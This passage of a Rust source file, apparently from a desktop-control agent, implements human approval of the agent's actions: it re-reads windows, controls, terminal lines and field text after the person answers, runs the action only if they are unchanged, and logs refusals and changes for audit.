//! What an approval covers: exactly the action on its card, once.
//!
//! An action that needs the person's approval waits for it with the seat let go of, for as long as
//! they take ([`approve`]). They, other requests and the applications go on meanwhile, so what the
//! card showed may be gone or be something else by the time they answer. The target is therefore
//! read when the card is made and again once it is approved, and the action goes ahead only when
//! both are the same ([`Card::difference`]): the window and its title, the control and what stands
//! by it, a terminal's last lines, the text of the field, how the place looks where nothing else
//! tells what it is, and what the policy says of it. Otherwise the approval is used up and the
//! request is told what changed: it looks again, and may ask again.
//!
//! A terminal's command line and a field's text are read once they have settled (`settled.rs`):
//! the card shows all of what a key would run or send, or says that it couldn't be read in full.

use std::collections::HashMap;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, Instant};

use skyarch_a11y::{A11y, Info, Node, PASSWORD, States};
use skyarch_apps::Apps;
use skyarch_hypr::{Address, Instance, Window};
use skyarch_tools::{Action, Point};
use skyarch_wayland::{Frame, Rect};

use crate::agent::{ask_focus, asking, click_again};
use crate::approvals::{Asking, Outcome, Size};
use crate::audit::key;
use crate::chats::{Chats, State, Stopped};
use crate::commands::Cover;
use crate::compared::{title, without_times};
use crate::controls::{self, Content, Control, Controls};
use crate::desktop::{Front, pointed};
use crate::entries::{self, Unagreed};
use crate::kitty::{Asks, CommandLine, Ends, Kitty, Prompt, Terminal};
use crate::left;
use crate::line::{Line, Typed};
use crate::policy::{Effect, Tier, Verdict, control_at, is_terminal};
use crate::private;
use crate::repeats::{self, Declined, Deed};
use crate::seat::Taken;
use crate::secrets::Secrets;
use crate::settled::{self, Doubt};
use crate::software::fact;
use crate::stops;

/// How long the approval's own card may take to leave the place a click goes to.
pub(crate) const UNCOVER: Duration = Duration::from_millis(1500);
/// How long after a difference the target is looked at once more.
const MOMENT: Duration = Duration::from_millis(400);
/// The last lines of a terminal compared: what a key there answers.
const TERMINAL_LINES: usize = 6;
/// How long after a key in a window what it did there may take to show: a key's effect can't be
/// recognized, as typed text can.
const PRESSED: Duration = Duration::from_millis(400);
/// How high a text cursor is at least, in pixels.
const LINE: u32 = 12;
/// The longest a changed title or label is told, in characters.
const TOLD: usize = 60;

/// A window as its card saw it.
#[derive(Debug, Clone, PartialEq, Eq)]
struct Seen {
    address: Address,
    pid: i64,
    class: String,
    title: String,
}

impl Seen {
    fn all(windows: &[Window]) -> Vec<Seen> {
        windows
            .iter()
            .map(|w| Seen {
                address: w.address,
                pid: w.pid,
                class: w.class.clone(),
                title: w.title.clone(),
            })
            .collect()
    }
}

/// A window's controls, and the bus to ask more of them on.
type Tree<'a> = (&'a A11y, &'a Window, &'a Controls);

/// The trees of an action's windows, each read once.
struct Trees<'h> {
    hyprland: &'h Instance,
    read: HashMap<Address, Option<Controls>>,
}

impl Trees<'_> {
    fn of<'a>(&'a mut self, bus: Option<&'a A11y>, window: Option<&'a Window>) -> Option<Tree<'a>> {
        let (bus, window) = bus.zip(window)?;
        self.read
            .entry(window.address)
            .or_insert_with(|| controls::read_all(bus, self.hyprland, window))
            .as_ref()
            .map(|controls| (bus, window, controls))
    }
}

/// What a terminal shows of what a key there does: at a shell's prompt its directory and command
/// line; with a program running, that and the end of the screen, but for its clocks (a status
/// bar's).
#[derive(Debug, Clone, PartialEq, Eq)]
struct Screen {
    cwd: Option<String>,
    program: Option<String>,
    line: String,
    end: String,
}

impl Screen {
    fn of(prompt: &Prompt) -> Screen {
        let Terminal {
            screen,
            cwd,
            program,
        } = &prompt.terminal;
        let end = match program {
            Some(_) => without_clocks(&ending(screen)),
            None => String::new(),
        };
        Screen {
            cwd: cwd.clone(),
            program: program.clone(),
            line: prompt.line.text.clone(),
            end,
        }
    }
}

fn without_clocks(text: &str) -> String {
    let lines: Vec<String> = text.lines().map(|l| without_times(l, true)).collect();
    lines.join("\n")
}

/// What a request has asked of the person and not been given.
#[derive(Debug, Default)]
pub struct Asked {
    /// What they declined, latest last.
    declined: Vec<(Card, Deed)>,
    /// The same, for every action to be held to.
    pub repeats: Declined,
    /// The action last approved whose approval no longer fitted, and why.
    changed: Option<(String, String)>,
    /// When the person was last waited for, and whether they said no.
    answered: Option<(Instant, bool)>,
    /// What is being done now.
    doing: Option<Deed>,
    /// What was done and never answered: it may have worked.
    unsure: Vec<Deed>,
    /// How many web pages the request has read.
    pub pages: usize,
    /// The number of the approval the person just answered with "Allow for this request".
    pub allowed: Option<u32>,
    /// What that allows, until they say no to anything.
    pub cover: Option<Cover>,
}

/// What the audit log says when a control was told to act and didn't answer.
pub const UNANSWERED: &str = "the control gave no answer";
/// Why the person is asked again, when what they approved got no answer.
const MAY_HAVE_WORKED: &str = "it got no answer the last time and may have worked already, so look \
                               before you approve it once more";

/// How many declined actions of a request are remembered with what was there.
const DECLINED: usize = 8;

impl Asked {
    /// `deed` is about to be done.
    pub fn does(&mut self, deed: &Deed) {
        self.repeats.does(deed);
        self.doing = Some(deed.clone());
    }

    /// The action that was about to be done has ended, as `outcome` says.
    pub fn did<T>(&mut self, outcome: &Result<T, Stopped>) {
        let Some(deed) = self.doing.take() else {
            return;
        };
        let unsure = matches!(outcome, Err(e) if e.logged == Some(UNANSWERED));
        if unsure || outcome.is_ok() {
            self.unsure.retain(|was| !was.there(&deed));
        }
        if unsure {
            self.unsure.push(deed);
        }
    }

    /// Why `deed` is asked about again, if it is.
    fn again(&mut self, asking: &Asking, deed: &Deed) -> String {
        let changed = self.changed.take_if(|(action, _)| *action == asking.action);
        let unsure = self.unsure.iter().any(|was| was.alike(deed));
        let mut why: Vec<String> = changed.map(|(_, why)| why).into_iter().collect();
        why.extend(unsure.then(|| MAY_HAVE_WORKED.to_owned()));
        settled::visible(&why.join("; "))
    }

    /// The wait for the person is over, as `outcome` says.
    pub fn waited(&mut self, id: u32, outcome: &Outcome) {
        let declined = matches!(outcome, Outcome::Answered(answer) if !answer.approved);
        if declined {
            self.cover = None;
        }
        let allowed =
            matches!(outcome, Outcome::Answered(answer) if answer.approved && answer.for_request);
        self.allowed = allowed.then_some(id);
        self.answered = Some((Instant::now(), declined));
    }

    /// The person was asked something else than for an approval, and that is over.
    pub fn told(&mut self) {
        self.answered = Some((Instant::now(), false));
    }

    /// The user wrote something more while the request ran: what they declined may be asked for again, as in a
    /// new request. It still needs their yes: how strictly it is held to their no stays ([`Declined`]).
    pub fn heard(&mut self) {
        self.declined.clear();
        // What they allowed was for the request as it was then.
        self.cover = None;
        self.allowed = None;
    }

    /// Refuses a call `sent` before the last wait for the person was over: whoever sent it didn't
    /// know how that ended, nor what is there now.
    pub fn answered_since(&self, sent: Instant) -> Result<(), Stopped> {
        match self.answered.filter(|(at, _)| sent < *at) {
            None => Ok(()),
            Some((_, true)) => Err(Stopped::changed(
                "it was sent before the person declined another call",
                "not done: it was sent before the person declined a call of yours. Go by their \
                 no, and observe before anything else"
                    .into(),
            )),
            Some((_, false)) => Err(Stopped::changed(
                "it was sent before a wait for the person was over",
                "not done: it was sent before the user had answered about a call of yours, and \
                 things may have changed since: observe, then go on"
                    .into(),
            )),
        }
    }

    fn decline(&mut self, card: Card, deed: Deed, effect: Effect) {
        if self.declined.len() == DECLINED {
            self.declined.remove(0);
        }
        let tier = if card.strict {
            Tier::Physical
        } else {
            Tier::Confirm
        };
        let why = card.asking.as_ref().map(|a| a.why.clone());
        self.repeats.note(
            deed.clone(),
            tier,
            why.unwrap_or_default(),
            effect != Effect::None,
        );
        self.declined.push((card, deed));
    }

    /// Whether the person declined just this: the same, in whatever way it is done, and nothing
    /// there has changed.
    fn was_declined(&self, card: &Card, deed: &Deed) -> bool {
        self.declined.iter().any(|(was, done)| {
            let mut now = card.clone();
            if let (Some(now), Some(was)) = (&mut now.asking, &was.asking) {
                now.action.clone_from(&was.action);
            }
            // A control picked by its number is used whatever is in front of it.
            if was.fronts.is_empty() || now.fronts.is_empty() {
                now.fronts.clone_from(&was.fronts);
            }
            done.same(deed)
                && (was.difference(&now).is_none()
                    // Only what is known of the focus changed: the agent picked a field for the
                    // same text, or can't tell any more which one it was.
                    || (deed.is_keys()
                        && was.control.is_none() != now.control.is_none()
                        && was.elsewhere(&now.windows, &now.fronts).is_none()))
        })
    }
}

/// What an action is done to, as read once.
#[derive(Debug, Clone, Default)]
struct Card {
    /// Whether it needs a key press: then more is compared, and less taken for a change that
    /// means nothing.
    strict: bool,
    /// What the person is shown, with the tier the policy gives.
    asking: Option<Asking>,
    refused: bool,
    /// What it ends, where it closes a terminal: that is what is agreed to, and not the terminal's
    /// title, which follows what runs there.
    ends: Option<Ends>,
    /// What it is done to, as the audit log names it.
    logged: String,
    /// The windows it is done in.
    windows: Vec<Seen>,
    /// What is in front at each place the pointer is used.
    fronts: Vec<Front>,
    /// The controls there, with their place and window, for the last look ([`last_look`]).
    under: Vec<(Point, Window, Control)>,
    /// The control, by its node, with its name and whether it is on.
    control: Option<(Node, String)>,
    /// The names and labels by it.
    by: Vec<String>,
    /// What else its windows hold that it may act on.
    content: Vec<Content>,
    /// The text of the field the keys go to.
    field: Option<String>,
    /// How long the command line or the field's text is, for the audit log.
    size: Option<Size>,
    /// What a terminal shows of what a key there does.
    terminal: Option<Screen>,
    /// How the place looks, where no control or terminal says what it is; `None` where it can't be
    /// captured, which the card says.
    pictures: Vec<Option<Frame>>,
    /// The app it starts, where the person hasn't agreed to that yet.
    starts: Option<Unagreed>,
    /// Why the person isn't asked: nothing at all tells what one of the places is, neither its picture
    /// nor what can be read, or it is a command that can't be shown.
    blind: Option<Different>,
}

/// What the audit log says when nothing told what a place is ([`Card::blind`]).
pub const BLIND: &str = "its target can't be looked at";
/// What the audit log says when a command or a message has a text in it that no card shows.
pub const HIDDEN: &str = "it has in it what was typed into a password field";
const UNSHOWABLE: &str = "the command or the text has in it what was typed into a password field, and \
                          no card shows that. If it is for a password field, pick that first; \
                          otherwise clear it and do it without that text, or leave this to the \
                          person";
/// What the card says when it leaves something out for that.
const LEFT_OUT: &str = "what is hidden here was typed into a password field before";
/// What the card says when a window can't be captured.
const UNSEEN: &str = "skyarch can't take a picture of this window, so after your answer it checks \
                      only what it can read there";

/// Why an approval no longer fits.
#[derive(Debug, Clone, PartialEq, Eq)]
struct Different {
    /// For the audit log, in the program's own words.
    logged: &'static str,
    /// For the person and the model: with titles, labels and commands.
    told: String,
}

impl Different {
    fn new(logged: &'static str, told: String) -> Different {
        Different { logged, told }
    }
}

impl From<&'static str> for Different {
    fn from(why: &'static str) -> Different {
        Different::new(why, why.into())
    }
}

/// The target couldn't be looked at.
impl From<String> for Different {
    fn from(why: String) -> Different {
        Different::new("its target can't be looked at any more", why)
    }
}

impl Card {
    /// What is different `now`, in a few words for the model and the person; `None` when the
    /// approval still covers the action.
    fn difference(&self, now: &Card) -> Option<Different> {
        if let Some(why) = self.elsewhere(&now.windows, &now.fronts) {
            return Some(why);
        }
        if now.refused {
            let why = now.asking.as_ref().map_or("", |a| a.why.as_str());
            return Some(Different::new(
                "the target is refused now",
                format!("the target is one that is refused now ({why})"),
            ));
        }
        // Without its control, what else can't be told of it follows from that.
        let lost = self.control.is_some() && now.control.is_none();
        if let Some(why) = now.blind.as_ref().filter(|_| !lost) {
            return Some(why.clone());
        }
        if let Some(is) = &now.starts
            && self.starts.as_ref().is_none_or(|was| is.differs(was))
        {
            return Some(Different::new(
                "the app runs something else now",
                format!(
                    "the app {} has changed meanwhile",
                    settled::visible(&is.name)
                ),
            ));
        }
        if self.control != now.control {
            let told = match (&self.control, &now.control) {
                (Some((_, a)), Some((_, b))) if a != b => {
                    format!("the control there is now {}, it was {}", told(b), told(a))
                }
                // A picked control that is gone is told when it is read.
                (Some((_, a)), None) => format!(
                    "it can't be told any more what has the keyboard, it was {}",
                    told(a)
                ),
                _ => "another control has the keyboard".into(),
            };
            return Some(Different::new("the control is another one now", told));
        }
        // Before what the card says of it: the field's text isn't repeated.
        if self.field != now.field {
            return Some("the text in the field changed".into());
        }
        if let (Some(was), Some(is)) = (&self.ends, &now.ends)
            && !was.covers(is)
        {
            return Some(Different::new(
                "it would end another program now",
                format!("now {} there, and before {}", is.told(), was.told()),
            ));
        }
        // What needs less now than what the person agreed to is covered.
        if let (Some(a), Some(b)) = (&self.asking, &now.asking)
            && ((self.ends.is_none()
                && (!same_target(a, b) || a.action != b.action || self.detail(a) != now.detail(b)))
                || b.tier > a.tier)
        {
            let (logged, told) = if b.tier > a.tier && self.ends.is_some() {
                (
                    "the policy asks for more now",
                    format!("it needs more now ({})", b.why),
                )
            } else if !same_target(a, b) {
                (
                    "the target is another one now",
                    format!("the target is now {}, it was {}", b.target, a.target),
                )
            } else if let (Some(was), Some(is)) = (&self.terminal, &now.terminal)
                && was.line != is.line
            {
                let (was, is) = told_both(&was.line, &is.line);
                (
                    "the command line changed",
                    format!("the command line is now {is}, it was {was}"),
                )
            } else if self.detail(a) != now.detail(b) {
                (
                    "the text it would act on changed",
                    format!(
                        "what it would act on is now {}, it was {}",
                        told(&b.detail),
                        told(&a.detail)
                    ),
                )
            } else if a.action != b.action {
                (
                    "it would do something else now",
                    format!("it would now be {}, it was {}", b.action, a.action),
                )
            } else {
                (
                    "the policy asks for more now",
                    format!("it needs more now ({})", b.why),
                )
            };
            return Some(Different::new(logged, told));
        }
        if self.by != now.by {
            return Some(Different::new(
                "what is by it changed",
                format!(
                    "what is by it changed: {} is there now, it was {}",
                    new_among(&now.by, &self.by),
                    new_among(&self.by, &now.by)
                ),
            ));
        }
        if self.terminal != now.terminal {
            return Some("what the terminal shows changed".into());
        }
        if let Some(why) = self.other_content(now) {
            return Some(why);
        }
        let same = self.pictures.len() == now.pictures.len()
            && self.pictures.iter().zip(&now.pictures).all(|p| match p {
                (Some(a), Some(b)) => b.changed_since(a).is_none_or(|r| is_caret(r, self.strict)),
                (Some(_), None) => false,
                // The person was told that it isn't compared.
                (None, _) => true,
            });
        (!same).then(|| "that place looks different now".into())
    }

    /// The card's detail as it is compared: with a program running in the terminal, it holds the
    /// end of its screen, where a clock may tick.
    fn detail(&self, asking: &Asking) -> String {
        match &self.terminal {
            Some(screen) if screen.program.is_some() => without_clocks(&asking.detail),
            _ => asking.detail.clone(),
        }
    }

    /// What its windows hold that is different `now`.
    fn other_content(&self, now: &Card) -> Option<Different> {
        if self.content.len() != now.content.len() {
            return Some("what its window shows can't be compared any more".into());
        }
        for (was, is) in self.content.iter().zip(&now.content) {
            if was.fields != is.fields {
                return Some("the text in a field of its window changed".into());
            }
            for (what, logged, was, is) in [
                (
                    "an amount",
                    "an amount in its window changed",
                    &was.amounts,
                    &is.amounts,
                ),
                (
                    "what is selected",
                    "what is selected in its window changed",
                    &was.selected,
                    &is.selected,
                ),
            ] {
                if was != is {
                    return Some(Different::new(
                        logged,
                        format!(
                            "{what} in its window changed: {} is there now, it was {}",
                            new_among(is, was),
                            new_among(was, is)
                        ),
                    ));
                }
            }
        }
        None
    }

    /// Notes what stands by `at` in the window of `tree`, and what else that holds; with
    /// `selection`, what is selected in it. False when that can't all be read, so that a picture
    /// must tell.
    fn look(&mut self, tree: Option<Tree<'_>>, at: Point, selection: bool) -> bool {
        let Some((bus, window, controls)) = tree else {
            return false;
        };
        let walked = &controls.walked;
        let by = controls::around(bus, window, walked, at, self.strict);
        let selection = selection || self.strict;
        let content = controls::content(bus, window, walked, self.strict, selection);
        // More than could be read: with a key press, the rest counts as well.
        let whole = !(self.strict && controls.truncated);
        let read = by.is_some() && content.is_some() && whole;
        self.by.extend(by.unwrap_or_default());
        self.content.extend(content);
        read
    }

    /// Notes what the window of `tree` holds, where its picture would have told; false when that
    /// is nothing.
    fn hold(&mut self, tree: Option<Tree<'_>>) -> bool {
        let content = tree.and_then(|(bus, window, controls)| {
            controls::content(bus, window, &controls.walked, self.strict, true)
        });
        let some = content.filter(|c| {
            let holds = |of: &[String]| of.iter().any(|text| !text.trim().is_empty());
            !c.fields.is_empty() || holds(&c.amounts) || holds(&c.selected)
        });
        let read = some.is_some();
        self.content.extend(some);
        read
    }

    /// Whether it is done elsewhere, now that `is` are its windows and `fronts` what is in front.
    fn elsewhere(&self, is: &[Seen], fronts: &[Front]) -> Option<Different> {
        let was = &self.windows;
        let other = |(a, b): (&Seen, &Seen)| (a.address, a.pid) != (b.address, b.pid);
        if was.len() != is.len() || was.iter().zip(is).any(other) {
            let names = |windows: &[Seen]| {
                let names: Vec<&str> = windows.iter().map(|w| w.class.as_str()).collect();
                if names.is_empty() {
                    "none".to_owned()
                } else {
                    names.join(" and ")
                }
            };
            return Some(Different::new(
                "its window is another one now",
                format!(
                    "the window there is another one now ({}, it was {})",
                    names(is),
                    names(was)
                ),
            ));
        }
        if self.fronts != fronts {
            return Some("something else is in front there now".into());
        }
        for (a, b) in was.iter().zip(is) {
            let titled = |w: &Seen| self.ends.is_none().then(|| title(&w.title, self.strict));
            if a.class != b.class || titled(a) != titled(b) {
                return Some(Different::new(
                    "its window's title changed",
                    format!(
                        "the title of {} is now {}, it was {}",
                        a.class,
                        told(&b.title),
                        told(&a.title)
                    ),
                ));
            }
        }
        None
    }
}

/// The first of `these` that isn't among the `others`, quoted.
fn new_among(these: &[String], others: &[String]) -> String {
    these
        .iter()
        .find(|l| !others.contains(l))
        .map(|l| told(l))
        .unwrap_or_else(|| "nothing".into())
}

/// Whether what changed in a picture is a text cursor that blinks. `strict`, one as high as a
/// line of text: a `−` that became a `+` changed less.
fn is_caret(changed: Rect, strict: bool) -> bool {
    changed.is_caret() && (!strict || (changed.width <= 4 && changed.height >= LINE))
}

/// A few words of the screen's, quoted.
fn told(text: &str) -> String {
    let mut short: String = text.chars().take(TOLD).collect();
    if short.len() < text.len() {
        short.push('…');
    }
    format!("“{}”", short.replace('\n', " ⏎ "))
}

/// Two texts that aren't the same, quoted like [`told`], from shortly before the first difference:
/// what was added to a long command stands behind what fits.
fn told_both(was: &str, is: &str) -> (String, String) {
    /// How much of what both begin with is told.
    const SHARED: usize = 20;
    let same = was.chars().zip(is.chars()).take_while(|(a, b)| a == b);
    let same = same.count();
    let longest = was.chars().count().max(is.chars().count());
    let skipped = if longest > TOLD {
        same.saturating_sub(SHARED)
    } else {
        0
    };
    let part = |text: &str| {
        let rest: String = text.chars().skip(skipped).collect();
        let told = told(&rest);
        if skipped > 0 {
            told.replacen('“', "“…", 1)
        } else {
            told
        }
    };
    (part(was), part(is))
}

/// Asks the person to approve `action`, which `verdict` says needs it, and waits for their answer
/// with the seat let go of. The windows it is done in stay the request's meanwhile. `Ok` only when
/// they approved and the target is still what the card showed, with its control as it is now; `id`
/// is the action's audit record, `deed` what it does. `gave_up` says the harness that asked for it no longer waits.
#[allow(clippy::too_many_arguments)]
pub fn approve(
    held: &mut Taken<'_>,
    apps: &Apps,
    id: &str,
    action: &Action,
    target: Option<&Control>,
    effect: Effect,
    verdict: Verdict,
    deed: &Deed,
    gave_up: &AtomicBool,
) -> Result<Option<Control>, Stopped> {
    let strict = verdict.tier == Tier::Physical;
    let private = verdict.private.is_some();
    let (card, _) = read(held, apps, action, target, effect, Some(verdict), strict)?;
    if let Some(why) = &card.blind {
        return Err(Stopped::from(format!("not done: {}", why.told)).logged(Some(why.logged)));
    }
    for window in held.desktop.aimed(action).map_err(|e| e.to_string())? {
        held.desktop.claim(&window);
    }
    let hyprland = held.desktop.hyprland().clone();
    let gone = || {
        if gave_up.load(Ordering::SeqCst) {
            return Some("the agent no longer waits for it".to_owned());
        }
        // Hyprland not answering for once is no closed window.
        for front in &card.fronts {
            if let Front::Layer(was) = front
                && let Ok(layers) = hyprland.layers()
                && !layers
                    .iter()
                    .any(|l| (l.pid, &l.namespace) == (was.pid, &was.namespace))
            {
                return Some(format!("{} closed", was.namespace));
            }
        }
        let open = hyprland.windows().ok()?;
        card.windows
            .iter()
            .find(|w| !open.iter().any(|o| o.address == w.address))
            .map(|w| format!("{} ({}) closed", w.class, told(&w.title)))
    };
    let asking = wait(
        held, id, action, &card, effect, private, deed, gave_up, &gone,
    )?;
    let chats = held.agent.running().clone();
    let asked = held.desktop.serving();
    let ended = || over(&chats, asked, gave_up);
    let look = |held: &mut Taken<'_>| -> Result<_, Different> {
        uncovered(held, action)?;
        let (now, control) = read(held, apps, action, target, effect, None, strict)?;
        match card.difference(&now) {
            None => last_look(held, action, &now, control),
            Some(why) => Err(why),
        }
    };
    let settle = settling(held, apps, action);
    let checked = look_after(
        held,
        || _ = stops::pause(settle),
        ended,
        |held| {
            held.agent.read_focus_again();
            if let (Some((node, _)), Action::Type { .. } | Action::Key { .. }) =
                (&card.control, action)
            {
                ask_focus(&held.agent, &held.desktop, apps, false);
                // Where that went is read below: into another field, it isn't done.
                if click_again(held, node) {
                    ask_focus(&held.agent, &held.desktop, apps, false);
                }
            }
        },
        look,
    )?;
    match checked {
        Ok(control) => {
            // What they saw, and nothing else.
            if let Some(entry) = &card.starts {
                entries::agree(entry);
            }
            // A window that opened meanwhile isn't this action's to follow.
            held.desktop.forget_action();
            Ok(control)
        }
        Err(why) => Err(no_longer_fits(
            held,
            id,
            asking.action,
            why.logged,
            why.told,
        )?),
    }
}

/// The action asked about as `action` isn't done though it was approved, as `told` says: that is
/// noted, and told the next time it is asked about.
pub fn no_longer_fits(
    held: &mut Taken<'_>,
    id: &str,
    action: String,
    logged: &'static str,
    told: String,
) -> Result<Stopped, Stopped> {
    if let Some(asked) = held.desktop.asked_mut() {
        asked.changed = Some((action, told.clone()));
    }
    held.audit
        .note(id, "changed", serde_json::json!({ "why": logged }))
        .map_err(|e| format!("cannot write the audit log: {e}"))?;
    Ok(Stopped::changed(
        logged,
        format!("approved, but not done: {told}, so the approval no longer fits"),
    ))
}

/// Has the person approve what no window has to do with: `asking` is all there is to compare, by
/// whoever does it. `logged` is what it is done to, for the audit log.
#[allow(clippy::too_many_arguments)]
pub fn agree(
    held: &mut Taken<'_>,
    id: &str,
    action: &Action,
    asking: Asking,
    logged: &str,
    effect: Effect,
    deed: &Deed,
    gave_up: &AtomicBool,
) -> Result<(), Stopped> {
    let card = Card {
        strict: asking.tier >= 2,
        asking: Some(asking),
        logged: logged.to_owned(),
        ..Card::default()
    };
    let gone = || {
        let left = gave_up.load(Ordering::SeqCst);
        left.then(|| "the agent no longer waits for it".to_owned())
    };
    wait(held, id, action, &card, effect, false, deed, gave_up, &gone)?;
    Ok(())
}

/// Refuses to go on with what was stopped, or is no longer waited for.
fn over(chats: &Chats, asked: Option<u32>, gave_up: &AtomicBool) -> Result<(), Stopped> {
    let stopping = asked.is_some_and(|asked| chats.stopping(asked));
    Stopped::over(stopping, gave_up.load(Ordering::SeqCst), false)
}

/// Shows `card` and waits for the person's yes, with the seat let go of; anything else is an error,
/// a stop meanwhile among them. Returns what was asked. `private` says that its text isn't told.
#[allow(clippy::too_many_arguments)]
fn wait(
    held: &mut Taken<'_>,
    id: &str,
    action: &Action,
    card: &Card,
    effect: Effect,
    private: bool,
    deed: &Deed,
    gave_up: &AtomicBool,
    gone: &dyn Fn() -> Option<String>,
) -> Result<Asking, Stopped> {
    let approvals = held
        .agent
        .approvals()
        .cloned()
        .ok_or("there is no shell to ask in")?;
    let mut asking = card.asking.clone().expect("a card to ask about has it");
    if let Some(asked) = held.desktop.asked_mut() {
        if asked.was_declined(card, deed) {
            return Err(repeats::again());
        }
        asking.again = asked.again(&asking, deed);
    }
    let chats = held.agent.running().clone();
    let asked = held.desktop.serving();
    let doing = |state| {
        if let Some(asked) = asked {
            chats.state(asked, state);
        }
    };
    doing(State::Asking);
    let ended = held.away(|| {
        let ended = approvals.ask(&asking, None, gone);
        // Another chat may hold the seat now.
        doing(State::Waiting);
        ended
    });
    doing(State::Acting);
    if let Some(asked) = held.desktop.asked_mut() {
        asked.waited(ended.id, &ended.outcome);
    }
    held.waited += ended.waited;
    let unwritten = |e: std::io::Error| format!("cannot write the audit log: {e}");
    held.audit
        .note(
            id,
            "approval",
            ended.record(asking.record(action.name(), &card.logged, card.size)),
        )
        .map_err(unwritten)?;
    let what = said(action, &asking, private);
    let outcome = ended.outcome;
    if matches!(&outcome, Outcome::Answered(answer) if !answer.approved)
        && let Some(asked) = held.desktop.asked_mut()
    {
        asked.decline(card.clone(), deed.clone(), effect);
    }
    outcome.approved(&what)?;
    // Over while it waited for the seat.
    over(&chats, asked, gave_up)?;
    Ok(asking)
}

/// Whether two cards name the same target, the later one maybe as it is known to have the focus by now.
fn same_target(was: &Asking, now: &Asking) -> bool {
    was.target == now.target || crate::policy::confirms(&now.target, &was.target)
}

/// How long to wait after the person's answer before it is looked at what `action` would be done to: the window
/// in front may have got the keyboard back with it, and names its field again then, which would be taken for what
/// the agent did next. A terminal isn't asked for its field.
fn settling(held: &Taken<'_>, apps: &Apps, action: &Action) -> Duration {
    let front = held.desktop.hyprland().active_window().ok().flatten();
    let windows = held.desktop.aimed(action).unwrap_or_default();
    let in_front = windows.iter().any(|w| {
        front
            .as_ref()
            .is_some_and(|front| front.address == w.address)
    });
    let terminal = windows.iter().any(|window| is_terminal(apps, window));
    match uses_focus(action) && in_front && !terminal {
        true => controls::CLICK_WAIT,
        false => Duration::ZERO,
    }
}

/// Whether `action` goes by what has the focus, or may change it as it is done.
fn uses_focus(action: &Action) -> bool {
    matches!(
        action,
        Action::Click { .. } | Action::Activate { .. } | Action::Type { .. } | Action::Key { .. }
    )
}

/// [`look_twice`] after the person's yes, once that has settled (`settle`), so that nothing is waited for
/// between the last look and the action. Whether the request has `ended` is asked after each wait, and after
/// the last look.
fn look_after<S, T>(
    on: &mut S,
    settle: impl FnOnce(),
    ended: impl Fn() -> Result<(), Stopped>,
    forgotten: impl Fn(&mut S),
    look: impl Fn(&mut S) -> Result<T, Different>,
) -> Result<Result<T, Different>, Stopped> {
    settle();
    ended()?;
    let checked = look_twice(on, forgotten, look, || {
        ended().map_err(|e| e.why)?;
        stops::pause(MOMENT);
        Ok(())
    });
    // Or while that was read.
    ended()?;
    Ok(checked)
}

/// Looks at what is there now, and once more after `moment` if that isn't what was approved: what is
/// different for a moment only (a menu that closes, a page being drawn, a tree read in part) is no
/// reason to ask again. Before each look the focus is `forgotten`: a reading still counts for a
/// while, and may be from before the answer. A field that was clicked is clicked again then.
fn look_twice<S, T>(
    on: &mut S,
    forgotten: impl Fn(&mut S),
    look: impl Fn(&mut S) -> Result<T, Different>,
    moment: impl FnOnce() -> Result<(), Different>,
) -> Result<T, Different> {
    let look = |on: &mut S| {
        forgotten(on);
        look(on)
    };
    look(on).or_else(|_| {
        moment()?;
        look(on)
    })
}

/// The action in words, for the chat: typed text by its length, as it may be a password, and so are
/// keys where it is `private`.
fn said(action: &Action, asking: &Asking, private: bool) -> String {
    let what = match action {
        Action::Type { text } => format!("Type {}", private::amount(text)),
        Action::Key { combos } if private => {
            let keys: Vec<&str> = combos.iter().map(|c| key(c)).collect();
            format!("Press {}", keys.join(", "))
        }
        _ => asking.action.clone(),
    };
    if asking.target.is_empty() {
        what
    } else {
        format!("{what} on {}", asking.target)
    }
}

/// Waits a moment for skyarch's own surfaces (the card just answered) to leave the places
/// `action` points at.
pub(crate) fn uncovered(held: &mut Taken<'_>, action: &Action) -> Result<(), String> {
    // Nothing is over a window that isn't shown.
    if held.desktop.unseen().map_err(|e| e.to_string())?.is_some() {
        return Ok(());
    }
    let points = pointed(action);
    let until = Instant::now() + UNCOVER;
    while held.desktop.on_shell(&points).map_err(|e| e.to_string())? {
        if !stops::pause_before(until, Duration::from_millis(50)) {
            return Err("skyarch's own window is in front of it".into());
        }
    }
    Ok(())
}

/// The last look, right before `action` is done: what was read `now` may have taken two seconds,
/// in which a window can open over the place, or a control become another. A few quick calls; the
/// control as it is.
fn last_look(
    held: &Taken<'_>,
    action: &Action,
    now: &Card,
    control: Option<Control>,
) -> Result<Option<Control>, Different> {
    let (windows, fronts) = places(held, action)?;
    if let Some(why) = now.elsewhere(&Seen::all(&windows), &fronts) {
        return Err(why);
    }
    let Some(bus) = held.agent.bus() else {
        return Ok(control);
    };
    for (at, window, control) in &now.under {
        let is = same_control(control, controls::again(bus, window, control))?;
        if control_at(std::slice::from_ref(&is), *at, 0).is_none() {
            return Err(Different::new(
                "the control has moved",
                format!("{} has moved", is.describe()),
            ));
        }
    }
    let Some(window) = windows.first() else {
        return Ok(control);
    };
    if let Some(control) = &control {
        let is = match action {
            // The click uses the control at its place: that has to be this one still.
            Action::Click { at: Some(at), .. } => {
                controls::at_point(bus, held.desktop.hyprland(), window, *at)
                    .ok()
                    .map(|hit| hit.control)
                    .filter(|there| there.node == control.node)
            }
            _ => controls::again(bus, window, control),
        };
        return same_control(control, is).map(Some);
    }
    if let (Some((node, name)), Action::Type { .. } | Action::Key { .. }) = (&now.control, action) {
        let focus = held.agent.aimed_in(&held.desktop, window);
        if focus.is_none_or(|(n, info)| n != *node || told_focus(&info) != *name) {
            return Err("another control has the keyboard".into());
        }
        if now.field.is_some() && bus.text(node).ok() != now.field {
            return Err("the text in the field changed".into());
        }
    }
    Ok(control)
}

/// The windows `action` is done in, and what is in front at each place the pointer is used. What
/// is under a layer isn't what is clicked.
fn places(held: &Taken<'_>, action: &Action) -> Result<(Vec<Window>, Vec<Front>), String> {
    let text = |e: crate::desktop::Error| e.to_string();
    let fronts = held.desktop.fronts(&pointed(action)).map_err(text)?;
    let mut windows = held.desktop.aimed(action).map_err(text)?;
    if !fronts.is_empty() {
        windows.retain(|w| fronts.contains(&Front::Window(w.address)));
    }
    Ok((windows, fronts))
}

/// `now`, if it is still what `was` was.
fn same_control(was: &Control, now: Option<Control>) -> Result<Control, Different> {
    let now = now.ok_or_else(|| {
        Different::new(
            "the control is gone",
            format!("{} is no longer on screen", was.describe()),
        )
    })?;
    if told_control(&now) == told_control(was) {
        return Ok(now);
    }
    Err(Different::new(
        "the control is another one now",
        format!(
            "the control there is now {}, it was {}",
            told(&told_control(&now)),
            told(&told_control(was))
        ),
    ))
